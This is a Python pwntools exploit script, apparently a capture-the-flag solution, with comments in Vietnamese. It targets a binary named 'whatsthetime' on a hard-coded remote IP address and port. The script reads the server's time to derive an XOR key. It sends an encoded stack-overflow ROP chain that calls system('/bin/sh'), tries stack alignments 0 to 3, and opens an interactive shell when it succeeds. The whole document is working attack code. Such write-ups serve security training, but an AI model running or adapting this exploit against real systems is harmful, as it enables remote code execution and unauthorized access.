from pwn import *
import time
import calendar
from datetime import datetime

elf = context.binary = ELF('./whatsthetime')
context.log_level = 'info' 

def xor_payload(data, start_seed):
    out = bytearray()
    curr_seed = start_seed
    for i in range(0, len(data), 4):
        chunk = data[i:i+4]
        while len(chunk) < 4:
            chunk += b'\x00'
        for j in range(4):
            seed_byte = (curr_seed >> (j * 8)) & 0xff
            out.append(chunk[j] ^ seed_byte)
        curr_seed += 1
    return bytes(out)

system_plt = elf.plt['system']
bin_sh_addr = next(elf.search(b"/bin/sh\x00"))
win_addr = elf.symbols['win']

rop = ROP(elf)
ret_gadget = rop.find_gadget(['ret'])[0]

# Thử căn chỉnh Stack từ 0 đến 3 lệnh 'ret'
for pad in range(4):
    log.info(f"[*] Đang thử căn chỉnh Stack với {pad} lệnh 'ret'...")
    
    # KẾT NỐI REMOTE
    p = remote('143.198.163.4', 3000) 
    
    p.recvuntil(b"Currently the time is: ")
    time_str = p.recvline().decode().strip()
    
    dt = datetime.strptime(time_str, "%a %b %d %H:%M:%S %Y")
    
    # QUAN TRỌNG: Dùng calendar.timegm() để lấy chính xác timestamp của server UTC.
    # Tránh bị lệch do múi giờ Local của máy tính bạn.
    seed = int(calendar.timegm(dt.timetuple()))
    seed = (seed // 60) * 60
    
    payload = b"A" * 68
    payload += p32(win_addr)            
    payload += p32(ret_gadget) * pad    
    payload += p32(system_plt)          
    payload += p32(win_addr)            
    payload += p32(bin_sh_addr)         
    
    final_payload = xor_payload(payload, seed)
    p.sendline(final_payload)
    
    time.sleep(0.5)
    
    # Kiểm tra xem Shell có sống không bằng lệnh echo
    p.sendline(b"echo PWNED_SUCCESS")
    
    try:
        output = p.recvuntil(b"PWNED_SUCCESS", timeout=2)
        if b"PWNED_SUCCESS" in output:
            log.success(f"[+] BINGO! Lấy Shell thành công trên Remote với {pad} lệnh 'ret'!")
            p.interactive()
            break
    except EOFError:
        log.warning(f"[-] Bị sập với {pad} lệnh ret. Thử trường hợp tiếp theo...")
    finally:
        # Đã sửa lỗi AttributeError ở đây. Hàm close() áp dụng được cho cả process lẫn remote.
        p.close()